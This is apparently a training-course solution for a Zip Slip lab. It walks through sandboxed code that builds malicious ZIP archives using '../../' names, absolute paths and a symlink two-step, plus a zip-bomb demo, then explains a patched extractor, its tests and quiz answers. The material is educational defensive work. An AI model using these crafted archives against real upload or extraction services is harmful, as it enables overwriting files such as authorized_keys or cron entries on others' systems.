# Solution — Lab 10.4 Zip Slip: archive extraction outside the destination

> **Spoiler warning.** This is the full answer. Try the hint in [LAB.md](LAB.md) first.
> **Time to follow along:** 20–30 minutes.
> **Where to run it:** any terminal with Python 3 (Linux, macOS, or `make lab-shell`). All commands run from
> `cd modules/10-server-side/labs/zip-slip` unless a step says otherwise. Standard library only. There is **no server**: the exploit imports `extract()` from `vulnerable/` or `patched/` and calls it on crafted archives inside a throwaway `/tmp/zipslip-*` sandbox, so nothing outside `/tmp` is touched. The exploit deletes the sandbox when it finishes; add `--keep` to leave it for inspection.

---

## 1. The bug in one paragraph

`vulnerable/extract.py` extracts ZIPs with its own loop instead of `zipfile.extractall()`:

```python
for info in zf.infolist():
    target = os.path.join(dest, info.filename)          # BUG: no containment check
    ...
    if stat.S_ISLNK(info.external_attr >> 16):             # BUG: symlink target unchecked
        os.symlink(zf.read(info).decode(), target)
        ...
    with zf.open(info) as src, open(target, "wb") as out:
        out.write(src.read())                            # BUG: unbounded size too
```

`info.filename` comes straight from the archive, which the attacker made. An entry named `../../pwned_relative.txt` walks up out of `dest`; an entry named with an absolute path makes `os.path.join` discard `dest` entirely. The loop writes wherever the name points. Like `unzip`, tar and many libraries, it also restores Unix symlinks, with whatever target the archive says, so a two-entry archive (`link -> /outside`, then `link/evil.txt`) writes through the link even though neither name contains `..`. It also reads each entry fully into memory (`src.read()`) with no size limit, so a tiny "zip bomb" can exhaust memory or disk. This is the **Zip Slip** pattern (Snyk, 2018), the archive version of path traversal (Lab 10.2).

## 2. Background you need

A ZIP file stores each entry's name as raw bytes in two places: a *local header* before the data and the *central directory* at the end. Nothing in the format says the name must be a "nice" relative path; `../`, `/abs/path` and `C:\` are all just bytes.

```
 upload.zip
 ┌─────────────────────────────┐
 │ local header  "readme.txt"  │
 │ data                        │
 │ local header  "../../pwned" │   <- attacker picks every name
 │ data                        │
 │ central directory           │   <- names again + sizes + Unix mode bits (external_attr)
 └─────────────────────────────┘
```

Python's own `zipfile.extractall()` sanitizes names (strips leading `/`, drive letters and `..` components), so the bug comes from hand-rolled loops like this one, or from other ecosystems' libraries (Java `ZipInputStream`, Go `archive/zip`, .NET `ZipArchive` leave it to you). `tarfile` before Python 3.12 is the notorious stdlib case: always pass `filter="data"`. Module README: [section 4, Zip slip and archive extraction](../../README.md#4-zip-slip-and-archive-extraction), plus [section 3](../../README.md#3-path-traversal-and-local-file-inclusion) for `realpath` + `commonpath`.

## 3. Step-by-step walkthrough

### Step 1 — Entry names are just bytes (LAB Setup and step 1)

```bash
# dir: modules/10-server-side/labs/zip-slip
python3 - <<'PY'
import zipfile; z = zipfile.ZipFile("/tmp/evil.zip", "w"); z.writestr("../../hi.txt", "x"); z.close()
print([i.filename for i in zipfile.ZipFile("/tmp/evil.zip").infolist()])
PY
```

```
['../../hi.txt']
```

`zipfile` happily *writes* that name. Look at the raw central-directory record (it starts with the signature `PK\x01\x02`):

```bash
python3 -c "d=open('/tmp/evil.zip','rb').read(); i=d.find(b'PK\x01\x02'); print(d[i:i+46+12])"
```

```
b'PK\x01\x02\x14\x03\x14\x00\x00\x00\x00\x00Y\xa4\x97]\x83\x16\xdc\x8c\x01\x00\x00\x00\x01\x00\x00\x00\x0c\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x80\x01\x00\x00\x00\x00../../hi.txt'
```

**What it means:** 46 bytes of fixed header fields (sizes, CRC, timestamps, the `\x0c\x00` = 12-byte name length, attributes), then the 12 name bytes `../../hi.txt`, unmodified. There's no validation in the format; whoever *extracts* must decide what's safe. (The date bytes in your output will differ.)

### Step 2 — Run the exploit against the vulnerable extractor (LAB step 2)

`--keep` leaves the sandbox on disk so you can look at it afterwards:

```bash
python3 exploit/exploit.py vulnerable --keep; echo "exit code: $?"
```

```
[*] archive entries: ['readme.txt', '../../pwned_relative.txt', '/tmp/zipslip-4g9w03dz/pwned_absolute.txt']
[*] extract() returned normally
[*] archive entries: ['link', 'link/pwned_symlink.txt']
[*] extract() returned normally
[+] file written outside destination: /tmp/zipslip-4g9w03dz/app/pwned_relative.txt
[+] file written outside destination: /tmp/zipslip-4g9w03dz/pwned_absolute.txt
[+] file written outside destination: /tmp/zipslip-4g9w03dz/outside/pwned_symlink.txt
EXPLOIT SUCCEEDED
[*] sandbox kept: /tmp/zipslip-4g9w03dz
exit code: 0
```

The exploit tries two archives. `upload.zip` uses `../../` and an absolute name; `symlink.zip` is the two-step (step 5 takes it apart). All three escapes worked.

**Where did the files land?** List the sandbox (use the path from *your* output; the random suffix differs each run), then delete it:

```bash
S=/tmp/zipslip-4g9w03dz
find $S | sort
ls -l $S/app/uploads/extracted2
rm -rf $S
```

```
/tmp/zipslip-4g9w03dz
/tmp/zipslip-4g9w03dz/app
/tmp/zipslip-4g9w03dz/app/pwned_relative.txt
/tmp/zipslip-4g9w03dz/app/uploads
/tmp/zipslip-4g9w03dz/app/uploads/extracted
/tmp/zipslip-4g9w03dz/app/uploads/extracted/readme.txt
/tmp/zipslip-4g9w03dz/app/uploads/extracted2
/tmp/zipslip-4g9w03dz/app/uploads/extracted2/link
/tmp/zipslip-4g9w03dz/outside
/tmp/zipslip-4g9w03dz/outside/pwned_symlink.txt
/tmp/zipslip-4g9w03dz/pwned_absolute.txt
/tmp/zipslip-4g9w03dz/symlink.zip
/tmp/zipslip-4g9w03dz/upload.zip
total 0
lrwxrwxrwx 1 root root 29 Dec 23 20:59 link -> /tmp/zipslip-4g9w03dz/outside
```

```
 /tmp/zipslip-XXXX/
 ├── upload.zip, symlink.zip
 ├── pwned_absolute.txt          <- entry "/tmp/zipslip-XXXX/pwned_absolute.txt": join() discarded dest
 ├── outside/
 │   └── pwned_symlink.txt       <- entry "link/pwned_symlink.txt", written through dest2/link
 └── app/
     ├── pwned_relative.txt      <- entry "../../pwned_relative.txt": up two levels from extracted/
     └── uploads/
         ├── extracted/          <- dest for upload.zip: the only place anything should be written
         │   └── readme.txt
         └── extracted2/         <- dest for symlink.zip
             └── link -> /tmp/zipslip-XXXX/outside
```

Under the hood:

```
 os.path.join(".../app/uploads/extracted", "../../pwned_relative.txt")
     = ".../app/uploads/extracted/../../pwned_relative.txt"  -> OS resolves to .../app/pwned_relative.txt

 os.path.join(".../app/uploads/extracted", "/tmp/zipslip-XXXX/pwned_absolute.txt")
     = "/tmp/zipslip-XXXX/pwned_absolute.txt"                 (absolute component resets the path)

 os.path.join(".../extracted2", "link/pwned_symlink.txt")
     = ".../extracted2/link/pwned_symlink.txt"               -> link is a symlink, so the OS writes
                                                                /tmp/zipslip-XXXX/outside/pwned_symlink.txt
```

In a real app `../../` reaches things like `~/.ssh/authorized_keys`, a cron file, a web-root script, or code that runs at the next deploy.

### Step 3 — Compare with Python's own `extractall()`

To see why the LAB says the stdlib zip extractor is safe, run this throwaway demo from a scratch directory (it builds an archive with `../../pwned.txt` and extracts it with `zipfile.extractall()` into `std/a/b`):

```bash
mkdir -p /tmp/zsdemo && cd /tmp/zsdemo
python3 - <<'PY'
import os, zipfile, shutil
with zipfile.ZipFile("slip.zip", "w") as z:
    z.writestr("readme.txt", "innocent"); z.writestr("../../pwned.txt", "x")
shutil.rmtree("std", ignore_errors=True); os.makedirs("std/a/b")
zipfile.ZipFile("slip.zip").extractall("std/a/b")
for root, d, f in os.walk("std"):
    for n in f: print("stdlib extractall wrote:", os.path.join(root, n))
PY
cd -
```

```
stdlib extractall wrote: std/a/b/readme.txt
stdlib extractall wrote: std/a/b/pwned.txt
```

`extractall` stripped the `../../` components and kept `pwned.txt` inside the destination. The vulnerable code re-implemented extraction and lost that protection.

### Step 4 — Run the exploit against the patched extractor

```bash
# dir: modules/10-server-side/labs/zip-slip
python3 exploit/exploit.py patched; echo "exit code: $?"
python3 exploit/exploit.py patched --legit; echo "exit code: $?"
```

```
[*] archive entries: ['readme.txt', '../../pwned_relative.txt', '/tmp/zipslip-y1qnqlxv/pwned_absolute.txt']
[*] extract() refused the archive: UnsafeArchive: entry '../../pwned_relative.txt' escapes destination
[*] archive entries: ['link', 'link/pwned_symlink.txt']
[*] extract() refused the archive: UnsafeArchive: symlink entry 'link' refused
EXPLOIT FAILED
exit code: 1
legit archive extracted: True
exit code: 0
```

**What it means:** the patched extractor validates *every* entry before writing *any*. It hit `../../pwned_relative.txt` second, raised `UnsafeArchive`, and wrote nothing, not even the innocent `readme.txt`. A hostile archive is rejected as a whole, not half-extracted. The symlink archive is refused on its first entry, because the patch reads the Unix mode bits and won't create links at all. The `--legit` run extracts `docs/readme.txt` and `img/logo.svg` normally.

### Step 5 — The symlink two-step, by hand (Hint)

The exploit's second archive, rebuilt by hand so you can watch it: the first entry is a **symlink** `link -> <somewhere outside>` and the second is `link/evil.txt`. Each name passes a naive check on its own. Run from a scratch directory, passing the lab path as an argument:

```bash
mkdir -p /tmp/zsdemo && cd /tmp/zsdemo
cat > demo.py <<'EOF'
import importlib.util, os, sys, zipfile, shutil
LAB = sys.argv[1]
def load(impl):
    spec = importlib.util.spec_from_file_location("x_" + impl, os.path.join(LAB, impl, "extract.py"))
    m = importlib.util.module_from_spec(spec); spec.loader.exec_module(m); return m
os.makedirs("outside", exist_ok=True)
outside = os.path.abspath("outside")
with zipfile.ZipFile("sym.zip", "w") as z:
    li = zipfile.ZipInfo("link"); li.external_attr = 0o120777 << 16   # S_IFLNK | 0777
    z.writestr(li, outside)                                              # symlink "content" = its target
    z.writestr("link/evil.txt", "via symlink")
for impl in ("vulnerable", "patched"):
    shutil.rmtree("dest", ignore_errors=True); os.makedirs("dest")
    if os.path.exists("outside/evil.txt"): os.remove("outside/evil.txt")
    try:
        load(impl).extract("sym.zip", "dest"); print(impl, "symlink archive: extracted")
    except Exception as e:
        print(impl, "symlink archive:", type(e).__name__, e)
    print("   dest contents:", sorted(os.listdir("dest")), " outside/evil.txt exists:", os.path.exists("outside/evil.txt"))
    if os.path.islink("dest/link"): print("   dest/link ->", os.readlink("dest/link"))
EOF
python3 demo.py "$OLDPWD"     # $OLDPWD = the lab directory you came from
cd -
```

```
vulnerable symlink archive: extracted
   dest contents: ['link']  outside/evil.txt exists: True
   dest/link -> /tmp/zsdemo/outside
patched symlink archive: UnsafeArchive symlink entry 'link' refused
   dest contents: []  outside/evil.txt exists: False
```

**What it means:** the vulnerable loop sees mode `0o120777` in `external_attr >> 16`, so it calls `os.symlink(<entry content>, dest/link)`, creating `dest/link -> /tmp/zsdemo/outside`. Entry 2's name, `link/evil.txt`, is inside `dest` as text, but `open("dest/link/evil.txt", "wb")` follows the link and writes `outside/evil.txt`. With `/etc` as the target, that's `/etc/evil.txt`. Note that a `..` check on names would pass both entries. The patched code reads the same mode bits and refuses symlink entries outright, before anything is written.

```
 entry 1  "link"            mode S_IFLNK, content "/tmp/zsdemo/outside"  -> dest/link -> /tmp/zsdemo/outside
 entry 2  "link/evil.txt"   join(dest, name) = dest/link/evil.txt        -> kernel follows link -> outside/evil.txt
```

### Step 6 — Zip bomb limits (stretch goal 3)

A 20 MiB file of zeros compresses to about 20 KB. The patched extractor allows at most 10 MiB per file:

```bash
cd /tmp/zsdemo
cat > bomb.py <<'EOF'
import importlib.util, os, sys, zipfile, shutil
spec = importlib.util.spec_from_file_location("p", os.path.join(sys.argv[1], "patched", "extract.py"))
m = importlib.util.module_from_spec(spec); spec.loader.exec_module(m)
with zipfile.ZipFile("bomb.zip", "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr("big.bin", b"\0" * (20 * 1024 * 1024))
print("bomb.zip on disk:", os.path.getsize("bomb.zip"), "bytes; declares", zipfile.ZipFile("bomb.zip").infolist()[0].file_size, "bytes")
shutil.rmtree("dest", ignore_errors=True)
try:
    m.extract("bomb.zip", "dest")
except m.UnsafeArchive as e:
    print("patched:", e)
print("dest contents after the failure:", os.listdir("dest"))
EOF
python3 bomb.py "$OLDPWD"
cd -
```

```
bomb.zip on disk: 20499 bytes; declares 20971520 bytes
patched: archive too large (possible zip bomb)
dest contents after the failure: []
```

The limit is enforced on bytes *actually decompressed*, in 64 KiB chunks, so a header that lies about the size doesn't help an attacker. Size limits can only trip *during* writing, after `big.bin` has been created and 10 MiB written to it, so the patched extractor deletes every file it created in this call (the truncated one included) before re-raising. `dest` is left empty. (Earlier versions of this lab left a 10 MiB truncated `big.bin` behind, a reminder that "validate first" can't cover limits you only learn while decompressing.)

## 4. The exploit, explained line by line

From `exploit/exploit.py`:

```python
def load(impl):
    spec = importlib.util.spec_from_file_location("extract_" + impl, os.path.join(LAB, impl, "extract.py"))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod
```
Import `vulnerable/extract.py` or `patched/extract.py` by path, so one exploit tests either implementation through the same `extract(zip_path, dest)` interface.

```python
sandbox = tempfile.mkdtemp(prefix="zipslip-")
dest = os.path.join(sandbox, "app", "uploads", "extracted")
```
Everything happens in a fresh temp directory, with `dest` two levels deep so `../../` has somewhere harmless to land. `main()` wraps the run in `try/finally` and `shutil.rmtree`s the sandbox afterwards (unless `--keep`), so repeated runs and `test.sh` leave nothing in `/tmp`.

```python
with zipfile.ZipFile(archive, "w") as z:
    z.writestr("readme.txt", "innocent")
    z.writestr("../../pwned_relative.txt", "written outside dest via ../")
    z.writestr(abs_target, "written outside dest via absolute path")
```
The first malicious archive: one innocent entry (real attacks hide among normal files), one relative traversal, one absolute path.

```python
link = zipfile.ZipInfo("link")
link.external_attr = 0o120777 << 16             # S_IFLNK | 0777: "this entry is a symlink"
z.writestr(link, outside)                         # a symlink's content is its target
z.writestr("link/pwned_symlink.txt", "written outside dest via a symlink")
```
The second archive, extracted into a separate `extracted2/`: the symlink two-step. The upper 16 bits of `external_attr` carry the Unix file mode; `0o120000` is `S_IFLNK`. ZIP stores a symlink's target as the entry's data.

```python
try:
    mod.extract(archive, dest)
except Exception as e:
    print(f"[*] extract() refused the archive: ...")
escaped = [p for p in (rel_target, abs_target, sym_target) if os.path.exists(p)]
```
Call the extractor, tolerate it refusing, then check the **filesystem**: success means a file exists outside `dest`, regardless of what `extract()` returned.

## 5. The fix, explained

```diff
+MAX_ENTRIES = 1000
+MAX_FILE = 10 * 1024 * 1024
+MAX_TOTAL = 50 * 1024 * 1024
+
+def _safe_target(dest_real: str, name: str) -> str:
+    if not name or "\x00" in name or "\\" in name or name.startswith("/") or (len(name) > 1 and name[1] == ":"):
+        raise UnsafeArchive(f"illegal entry name {name!r}")
+    target = os.path.realpath(os.path.join(dest_real, name))
+    if os.path.commonpath([dest_real, target]) != dest_real:
+        raise UnsafeArchive(f"entry {name!r} escapes destination")
+    return target

 def extract(zip_path: str, dest: str) -> list:
-    written = []
+    dest_real = os.path.realpath(dest)
+    os.makedirs(dest_real, exist_ok=True)
+    written, total = [], 0
     with zipfile.ZipFile(zip_path) as zf:
-        for info in zf.infolist():
-            target = os.path.join(dest, info.filename)          # BUG: no containment check
+        infos = zf.infolist()
+        if len(infos) > MAX_ENTRIES:
+            raise UnsafeArchive("too many entries")
+        # Validate everything before writing anything (no partial extraction of a hostile archive).
+        plan = []
+        for info in infos:
+            if stat.S_ISLNK(info.external_attr >> 16):
+                raise UnsafeArchive(f"symlink entry {info.filename!r} refused")
+            plan.append((info, _safe_target(dest_real, info.filename)))
+        try:
+            for info, target in plan:
                 ...
-            if stat.S_ISLNK(info.external_attr >> 16):             # BUG: symlink target unchecked
-                os.symlink(zf.read(info).decode(), target)
-                ...
-            with zf.open(info) as src, open(target, "wb") as out:
-                out.write(src.read())                            # BUG: unbounded size too
+                size = 0
+                with zf.open(info) as src, open(target, "xb") as out:   # "x": never overwrite
+                    written.append(target)       # created now; remove it too if we bail out below
+                    while chunk := src.read(65536):
+                        size += len(chunk)
+                        total += len(chunk)
+                        if size > MAX_FILE or total > MAX_TOTAL:
+                            raise UnsafeArchive("archive too large (possible zip bomb)")
+                        out.write(chunk)
+        except BaseException:
+            for path in written:                  # no partial or truncated files left behind
+                try:
+                    os.remove(path)
+                except OSError:
+                    pass
+            raise
```

Why each change closes a hole:

1. **Name pre-checks** reject empty names, NUL bytes, backslashes (Windows separators that a later tool might honour), leading `/`, and drive letters (`C:`). Absolute names never reach `join`.
2. **`realpath` + `commonpath` containment**, exactly as in Lab 10.2: compute where the OS would really write, then prove it's under `dest_real` component by component. `dest` itself is canonicalized first so both sides compare like with like.
3. **Two passes: plan, then write.** All names are validated before the first byte hits disk, so a malicious archive is rejected atomically.
4. **Symlink entries refused.** `external_attr >> 16` holds the Unix mode; `S_ISLNK` detects links. The patched extractor never calls `os.symlink`, and it rejects the archive rather than silently writing the link as a plain file, which closes the two-step escape.
5. **Limits on entry count, per-file size and total size**, counted on decompressed bytes in chunks. The header's declared size can lie; the counter can't.
6. **`open(target, "xb")`** fails if the file exists, so an archive can't overwrite something already in `dest` (or a file an earlier entry planted).
7. **Roll back on failure.** A size limit can only trip mid-write, so on any exception the extractor deletes every file this call created, including the truncated one (step 6). Pre-existing files are never touched: a path is recorded only after `open(..., "xb")` has created it.

**What it still does NOT cover:**
- **What the content does.** A perfectly contained `.py`, `.htaccess`, or `.php` in a served or importable directory is still dangerous.
- **Concurrency.** If another process writes into `dest` between validation and writing (for example, plants a symlink), the check can be raced. Extract into a fresh, private, empty temp directory, then move vetted files into place.
- **Cleanup of directories.** The rollback deletes files, but directories created for them (`docs/`, `img/`) stay behind, empty. Extracting into a fresh temp directory and deleting the whole directory on failure is still the robust pattern.
- **Other archive formats.** `tar` adds hard links, device files and setuid bits; use `tarfile` with `filter="data"`.
- Simplest real-world fix for ZIP in Python: use `zipfile.extractall()` (which sanitizes names) plus your own size limits.

## 6. Verify

```bash
# dir: modules/10-server-side/labs/zip-slip
bash test.sh
```

Real output:

```
== exploit vs vulnerable ==
[*] archive entries: ['readme.txt', '../../pwned_relative.txt', '/tmp/zipslip-qg5n486t/pwned_absolute.txt']
[*] extract() returned normally
[*] archive entries: ['link', 'link/pwned_symlink.txt']
[*] extract() returned normally
[+] file written outside destination: /tmp/zipslip-qg5n486t/app/pwned_relative.txt
[+] file written outside destination: /tmp/zipslip-qg5n486t/pwned_absolute.txt
[+] file written outside destination: /tmp/zipslip-qg5n486t/outside/pwned_symlink.txt
EXPLOIT SUCCEEDED
== exploit vs patched ==
[*] archive entries: ['readme.txt', '../../pwned_relative.txt', '/tmp/zipslip-ctk1vg_x/pwned_absolute.txt']
[*] extract() refused the archive: UnsafeArchive: entry '../../pwned_relative.txt' escapes destination
[*] archive entries: ['link', 'link/pwned_symlink.txt']
[*] extract() refused the archive: UnsafeArchive: symlink entry 'link' refused
EXPLOIT FAILED
== functional check vs patched ==
legit archive extracted: True
PASS
```

The exploit cleans up its own sandboxes. Clean up the demo files from steps 1, 3, 5 and 6 when you're done: `rm -rf /tmp/zsdemo /tmp/evil.zip`.

## 7. If you're stuck / common mistakes

| Symptom | Cause | Fix |
|---|---|---|
| `python3 exploit/exploit.py` crashes with `IndexError` | No implementation argument. | Run `python3 exploit/exploit.py vulnerable` or `... patched`. |
| You can't find the escaped files | The exploit deletes its `/tmp/zipslip-XXXX/` sandbox when it finishes. | Run with `--keep`, then look at the paths on the `[+] file written outside destination` lines (step 2). |
| `zipfile.extractall()` "isn't vulnerable" when you try it | Correct: it sanitizes names. | The bug is in the hand-rolled loop. Use `vulnerable/extract.py`'s `extract()`, or test `tarfile` on Python < 3.12 without `filter=`. |
| Your patch with `target.startswith(dest)` passes `test.sh` | The test has no sibling-directory case like `extracted-old/`. | Use `commonpath`; `startswith` is still wrong (Lab 10.2). |
| Your patch writes `readme.txt` before rejecting the archive | You validate inside the write loop. | Validate all entries first (build a plan), then write. |
| `FileExistsError` from the patched extractor on a re-run | `open(..., "xb")` refuses to overwrite. | Expected; extract into a new empty directory each time. |
| A `/tmp/zipslip-*` directory is left behind | You ran with `--keep`. | `rm -rf` that directory when you're done looking. |
| Your own extractor's symlink test "passes" but nothing escapes | It writes the link entry as a regular file instead of calling `os.symlink`, so there's no link to follow. | That's not a fix, just luck; refuse symlink entries explicitly so the archive is rejected. |

## 8. Check your understanding

1. Why is checking `".." in name` not enough to stop Zip Slip?
<details><summary>Answer</summary>
Absolute names (`/etc/cron.d/x`) contain no `..`, and `os.path.join` discards the destination for them. Names can also escape via symlinks created by earlier entries, Windows separators (`..\`), or drive letters. Canonicalize the final target with `realpath` and check containment with `commonpath`; that covers all of these at once.
</details>

2. Why does the patched extractor validate every entry before writing any?
<details><summary>Answer</summary>
So a hostile archive is rejected atomically. If it validated while writing, the innocent entries before the bad one would already be on disk, and an archive could be crafted so that early entries change the filesystem (for example create directories or links) in a way that affects later checks.
</details>

3. Explain the symlink two-step and why a name check alone misses it.
<details><summary>Answer</summary>
Entry 1 is a symlink `link -> /etc`; its name `link` is harmless. Entry 2 is `link/cron.d/evil`; as text it's inside `dest`. But once `link` exists on disk, writing `dest/link/cron.d/evil` follows the link into `/etc`. Refusing symlink entries (or re-checking with `realpath` after the link exists) closes it.
</details>

4. Why must size limits be enforced while reading, rather than by checking `info.file_size` up front?
<details><summary>Answer</summary>
`file_size` is a field in the archive, written by the attacker, and it can lie. The only trustworthy number is how many bytes the decompressor actually produced, so the patch counts chunk by chunk and stops once a limit is crossed.
</details>

5. The patched extractor deletes the files it created when a size limit trips. Why isn't that enough on its own in a real upload pipeline, and what would you do?
<details><summary>Answer</summary>
The rollback only covers files this call created; directories stay, a crash or `kill -9` mid-extraction skips the rollback, and anything reading `dest` concurrently may already have seen the partial files. Extract into a fresh, private temporary directory; on any `UnsafeArchive` (or other error), delete the whole directory; only after a fully successful extraction, scan/validate the files and move them into their final location.
</details>
